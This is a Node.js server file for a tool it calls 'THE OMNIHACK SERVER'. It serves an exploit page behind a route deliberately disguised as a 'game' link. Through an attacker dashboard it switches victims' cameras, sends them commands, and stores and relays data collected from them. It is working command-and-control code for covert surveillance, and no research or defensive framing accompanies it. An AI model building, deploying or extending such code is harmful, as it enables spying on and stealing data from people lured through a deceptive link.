const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: '*', methods: ['GET', 'POST'] }
});

app.use(express.json());
app.use(express.static('public'));

if (!fs.existsSync('data')) fs.mkdirSync('data');

app.get('/ping', (req, res) => {
  res.json({ ok: true, time: new Date().toISOString() });
});

// Masked URL — "gamechallenge" not "hack" or "victim"
app.get('/game/:id', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'exploit.html'));
});

// Old URL still works
app.get('/exploit/:id', (req, res) => {
  res.redirect(`/game/${req.params.id}`);
});

app.get('/dashboard/:id', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

app.get('/', (req, res) => {
  res.redirect('/dashboard/ATTACKER');
});

io.on('connection', (socket) => {
  console.log('[WS] Connected:', socket.id);

  socket.on('victim:join', (victimId) => {
    socket.join(`victim_${victimId}`);
    console.log(`[VICTIM] ${victimId} joined`);
    io.to(`attacker_${victimId}`).emit('victim:status', { connected: true });
  });

  socket.on('victim:leave', (victimId) => {
    console.log(`[VICTIM] ${victimId} left`);
    io.to(`attacker_${victimId}`).emit('victim:status', { connected: false });
  });

  socket.on('disconnect', () => {
    console.log('[WS] Disconnected:', socket.id);
  });

  socket.on('attacker:join', (victimId) => {
    socket.join(`attacker_${victimId}`);
    console.log(`[ATTACKER] watching victim ${victimId}`);
    // Send current status
    socket.emit('attacker:status', { connected: false });
  });

  // Attacker sends command to stop
  socket.on('attacker:stop', (victimId) => {
    io.to(`victim_${victimId}`).emit('attacker:stop', {});
    console.log(`[CMD] Stop sent to victim ${victimId}`);
  });

  // Attacker chooses camera
  socket.on('attacker:camera', ({ victimId, camera }) => {
    io.to(`victim_${victimId}`).emit('attacker:camera', { camera });
    console.log(`[CMD] Camera ${camera} sent to victim ${victimId}`);
  });

  socket.on('victim:data', ({ victimId, type, payload }) => {
    console.log(`[DATA] ${victimId} - ${type}`);

    const filename = `data/${victimId}_${type}.json`;
    let existing = [];
    if (fs.existsSync(filename)) {
      existing = JSON.parse(fs.readFileSync(filename, 'utf8'));
    }
    existing.push({ ...payload, receivedAt: new Date().toISOString() });
    fs.writeFileSync(filename, JSON.stringify(existing, null, 2));

    io.to(`attacker_${victimId}`).emit('victim:data', { victimId, type, payload });
  });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`\n⚡ THE OMNIHACK SERVER on port ${PORT}`);
  console.log(`   Game link:  /game/VICTIM_ID`);
  console.log(`   Dashboard:  /dashboard/VICTIM_ID\n`);
});